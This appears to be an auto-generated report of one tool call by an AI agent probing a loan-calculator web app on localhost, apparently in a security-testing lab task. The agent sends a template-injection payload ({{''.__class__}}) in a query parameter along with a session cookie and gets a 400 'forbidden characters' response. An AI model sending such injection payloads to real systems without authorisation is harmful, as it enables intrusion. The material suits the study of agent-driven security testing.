# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: probe_str_class
- **Call ID**: 3JD0gQTNsXVBZpMIsxY2xqnIyOM

## Parameters

Parameter generation took **4.32s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_str_class",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={{''.__class__}}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS4_g.D0GXmU7_m1n1jWuLbsYvzbRqCT8",
    "redirect-times": 0,
    "timeout": 10
  },
  "call_expectations": "~2s, expect 400 forbidden characters confirming uniform character-level filter on all curly-brace payloads"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS4_g.D0GXmU7_m1n1jWuLbsYvzbRqCT8'
https: auto
method: GET
query-params: principal={{''.__class__}}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (322 bytes):
GET /total_loan_payments?principal=%7B%7B%27%27.__class__%7D%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS4_g.D0GXmU7_m1n1jWuLbsYvzbRqCT8


[info] remote 127.0.0.1:32848 is open
[info] dns: 101ns, connect: 348.84µs, server: 4.644359ms, total: 5.880797ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-1778150906.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 02:34:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
